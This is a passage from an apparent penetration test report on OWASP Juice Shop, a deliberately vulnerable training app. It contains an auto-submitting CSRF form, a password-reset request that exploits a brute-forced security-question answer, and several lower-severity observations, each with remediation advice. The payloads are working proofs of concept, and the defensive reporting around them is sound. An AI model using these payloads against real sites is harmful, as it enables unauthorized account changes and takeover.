  <input type="hidden" name="username" value="pwnedByCSRF" />
</form>

<script>
  document.forms[0].submit();
</script>

```
Steps to reproduce:

1. Log in to the application using a valid account.
2. Open the malicious HTML page in the same browser (different tab or origin).
3. The page automatically submits the request to `/profile`.
4. Observe that the username is successfully changed to `pwnedByCSRF`.

Observed behavior:

- The request is accepted (HTTP 200 OK)
- The username is modified without user consent
- The browser automatically includes the authentication cookie

This confirms that the application is vulnerable to CSRF.

### Technical Analysis

The application does not implement standard CSRF protections:

- No CSRF token is required or validated
- No origin or referer validation is enforced
- Authentication relies solely on cookies, which are automatically included by the browser

Because browsers automatically attach cookies to cross-site requests, any external page can trigger authenticated actions if no additional validation is implemented.

### Root Cause

- Missing CSRF protection mechanism
- Lack of request origin validation
- Reliance on cookie-based authentication without additional safeguards

### Remediation

Implement proper CSRF protections for all state-changing endpoints:

- Use anti-CSRF tokens and validate them on the server
- Enforce `SameSite=Strict` or `SameSite=Lax` on authentication cookies
- Validate `Origin` and/or `Referer` headers for sensitive requests
- Avoid relying solely on cookies for authentication without additional verification
### References

- OWASP Top 10: A01:2021 – Broken Access Control
- CWE-352 – Cross-Site Request Forgery (CSRF)
- OWASP CSRF Prevention Cheat Sheet

---

### F-023 — Insecure Password Reset Mechanism Allows Account Takeover via Security Question Brute Force

**Severity:** High  
**OWASP Top 10:** A07:2021 – Identification and Authentication Failures  
**CWE:** CWE-640 – Weak Password Recovery Mechanism for Forgotten Password  
**Affected Component:** POST /rest/user/reset-password  

### Description

The `/rest/user/reset-password` endpoint is vulnerable to an insecure password reset mechanism. The application relies on security questions for identity verification but does not implement sufficient protections against brute-force attacks.

Testing confirmed that an attacker can repeatedly submit different answers to the security question without encountering account lockout, rate limiting, or additional verification controls. Using automated fuzzing techniques, the correct answer to the security question was identified, allowing unauthorized password reset for another user account.

The application does not enforce restrictions on the number of attempts and relies solely on knowledge-based authentication, which can be systematically guessed.

### Impact

An attacker can reset the password of another user account and gain unauthorized access.

Potential risks include:

- Full account takeover  
- Unauthorized access to user data  
- Loss of account integrity  
- Potential lateral movement if credentials are reused  

This vulnerability enables attackers to compromise accounts without prior authentication.

### Proof of Concept (PoC)

Request:

```http
POST /rest/user/reset-password HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/json

{
  "email":"jim@juice-sh.op",
  "answer":"Samuel",
  "new":"33baobao",
  "repeat":"33baobao"
}
```
Observed response:
```
HTTP/1.1 200 OK
```

The password for user `jim@juice-sh.op` was successfully reset after identifying the correct answer through repeated attempts.
### Technical Analysis

The application implements password reset using security questions but lacks essential protections:

- No rate limiting on reset attempts
- No account lockout after multiple failed attempts
- No CAPTCHA or secondary verification
- Unlimited guessing of security question answers

This allows attackers to use automated tools (e.g., fuzzers) to brute-force the answer and bypass authentication.

### Root Cause

- Reliance on weak knowledge-based authentication
- Missing brute-force protection mechanisms
- Lack of rate limiting and account lockout controls

### Remediation

- Implement rate limiting on password reset attempts
- Introduce account lockout after repeated failed attempts
- Replace security questions with secure reset mechanisms (e.g., email-based reset tokens)
- Add CAPTCHA or multi-factor verification for password reset workflows
- Monitor and alert on suspicious password reset activity

### References

- OWASP Top 10: A07:2021 – Identification and Authentication Failures
- CWE-640 – Weak Password Recovery Mechanism for Forgotten Password
- OWASP Authentication Cheat Sheet

---


## ** 5. Observations **

### O-001 — Weak Input Validation for Basket Identifier

**Severity:** Informational  
**OWASP Top 10:** A04:2021 – Insecure Design  
**Affected Component:** GET /rest/basket/{id}

### Description

The basket API accepts invalid identifiers such as negative numbers and zero without performing input validation.

Examples:

GET /rest/basket/-10  
GET /rest/basket/0
GET /rest/basket/1111111111111111111111111

All requests return:
```
HTTP/1.1 200 OK

{
  "status": "success",
  "data": null
}
```

Although the API does not expose sensitive data in these cases, it does not validate that the basket identifier is a valid positive integer. Proper validation would reject invalid identifiers with a `400 Bad Request` response.

### Impact

This issue does not directly introduce a security vulnerability. However, weak input validation may lead to inconsistent API behavior and could increase the attack surface if additional functionality is introduced.

### Recommendation

Implement server-side validation to ensure the basket identifier:

- Is a valid positive integer  
- Rejects invalid identifiers with `400 Bad Request`  
- Returns `404 Not Found` when the resource does not exist


### O-002 — Improper and Inconsistent Error Handling for Authentication and Validation Failures in File Upload API

**Severity:** Informational  
**OWASP Top 10:** A04:2021 – Insecure Design  
**Affected Component:** POST /profile/image/file  

### Description

The profile image upload API demonstrates improper and inconsistent error handling across different failure scenarios, including authentication, multipart validation, file type validation, and file size validation.

When sending requests without valid authentication:
```
POST /profile/image/file
```

Examples:  
  
- No authentication cookie  
- Invalid or tampered token  
  
The server responds with:
```
HTTP/1.1 500 Internal Server Error

Error: Blocked illegal activity by <IP>
```

This indicates that authentication failures are incorrectly handled as server-side errors rather than returning appropriate client error responses.

When sending malformed multipart requests (e.g., using an unexpected field name):
```
-F 'avatar=@tmp.png'
```

The server responds with:
```
HTTP/1.1 500 Internal Server Error  
  
MulterError: Unexpected field
```

This shows that multipart input validation errors are propagated as unhandled exceptions.

When uploading a non-image file while spoofing the MIME type:
```
-F 'file=@tmp.txt;type=image/png'
```

The server responds with:
```
HTTP/1.1 500 Internal Server Error  
  
Error: Illegal file type
```
This indicates that file type validation exists, but validation failures are incorrectly handled as server-side errors rather than returning a client error such as `400 Bad Request` or `415 Unsupported Media Type`.

When uploading an oversized image file:
```
-F 'file=@large.png;type=image/png'
```
The server responds with:
```
HTTP/1.1 500 Internal Server Error  
  
MulterError: File too large
```
This indicates that file size limits exist, but size validation failures are incorrectly handled as server-side errors rather than returning `413 Payload Too Large`.

In contrast, when sending JSON requests without a valid multipart file payload:
```
-H 'Content-Type: application/json'  
--data '{}'
```
The server correctly responds with:
```
HTTP/1.1 400 Bad Request  
  
{"error":"File is not passed"}
```
This demonstrates that error handling is **inconsistent across different execution paths**:

- JSON validation errors → correctly handled (`400`)
- Authentication failures → incorrectly handled (`500`)
- Multipart field validation errors → incorrectly handled (`500`)
- File type validation failures → incorrectly handled (`500`)
- File size validation failures → incorrectly handled (`500`)

### Impact

This issue does not directly introduce a critical security vulnerability. However:

- Authentication and validation failures are indistinguishable from server errors
- Clients cannot reliably differentiate between client-side and server-side issues
- Error responses expose internal implementation details (e.g., stack traces, middleware, file paths)
- Inconsistent error handling may complicate debugging, monitoring, and incident response
- Disclosure of internal components (e.g., multer, busboy) may aid reconnaissance

### Recommendation

- Return appropriate HTTP status codes:
    - `401 Unauthorized` for missing or invalid authentication
    - `403 Forbidden` for insufficient permissions
    - `400 Bad Request` for malformed multipart requests
    - `415 Unsupported Media Type` for invalid file types
    - `413 Payload Too Large` for oversized uploads
- Avoid using generic exceptions for expected control flow (e.g., authentication and validation failures)
- Implement centralized and consistent error handling across all middleware layers
- Explicitly handle `MulterError` and similar middleware exceptions
- Sanitize error responses to prevent disclosure of:
    - internal file paths
    - stack traces
    - framework and library details
- Ensure consistent API behavior regardless of request format (JSON vs multipart)


### O-003 — Weak Validation of Uploaded Image Content

**Severity:** Informational  
**OWASP Top 10:** A04:2021 – Insecure Design  
**Affected Component:** POST /profile/image/file  

### Description

The application accepts minimal valid image files (e.g., 1x1 pixel PNG images) without enforcing additional validation on image content.

A minimal PNG file (1x1 pixel) was successfully uploaded and accepted by the server.

This indicates that validation is limited to file format correctness (e.g., PNG structure) and does not enforce constraints such as:

- Minimum image dimensions  
- Content meaningfulness  
- File complexity  

### Impact

This issue does not directly introduce a security vulnerability. However:

- The system may store meaningless or placeholder content  
- Weak validation may allow abuse scenarios (e.g., storage misuse)  
- Indicates lack of business-level validation for uploaded content  

### Recommendation

- Enforce minimum image dimensions (e.g., width/height thresholds)  
- Validate image content based on business requirements  
- Consider rejecting extremely small or empty images  


### O-004 — Predictable and Publicly Accessible Profile Image Paths

**Severity:** Informational  
**OWASP Top 10:** A04:2021 – Insecure Design  
**Affected Component:** /assets/public/images/uploads/

### Description

Uploaded profile images are stored in a publicly accessible directory using predictable file names derived from user identifiers (e.g., `23.png`, `24.jpg`).

These resources can be accessed directly without authentication:

```bash
curl -I http://localhost:3000/assets/public/images/uploads/23.png
curl -I http://localhost:3000/assets/public/images/uploads/24.jpg
```
Both requests returned `200 OK`, confirming that the files are publicly accessible.

### Analysis

- File names are deterministically derived from user identifiers
- Uploaded files are served as public static resources
- No access control is enforced for retrieving these files

This design allows enumeration of uploaded files by iterating over predictable identifiers.

### Impact

This behavior does not represent a direct security vulnerability in isolation, particularly if profile images are intended to be public. However:

- It enables enumeration of user-related resources
- It exposes internal identifier patterns (e.g., user IDs)
- It may assist attackers during reconnaissance
- It could lead to unintended information disclosure if future uploads include sensitive content

### Recommendation

- Consider using non-predictable file names (e.g., UUIDs or hashed identifiers)
- Avoid exposing internal identifiers in publicly accessible file paths
- Apply access controls if uploaded content is intended to be private
- Clearly define whether uploaded assets are meant to be publicly accessible


### O-005 — Lack of Rate Limiting Across Application Endpoints

**Severity:** Informational  
**OWASP Top 10:** A04:2021 – Insecure Design  
**Affected Component:** Multiple application endpoints  

### Description

The application does not appear to enforce rate limiting or request throttling across tested endpoints.

Repeated requests could be sent to functionality such as file upload and other application features without receiving throttling responses such as `429 Too Many Requests`.

This indicates the absence of application-level protections against automated or excessive request volume.

### Impact

This issue does not directly introduce a critical vulnerability by itself. However:

- It may allow automated abuse of application functionality  
- It could increase server load under sustained or scripted traffic  
- It may facilitate brute-force, enumeration, or spam-style activity when combined with other weaknesses  

### Recommendation

- Implement rate limiting or throttling on sensitive and abuse-prone endpoints  
- Apply per-IP and/or per-account request limits where appropriate  
- Monitor abnormal request patterns and repeated automated activity  
- Return appropriate responses such as `429 Too Many Requests` when thresholds are exceeded  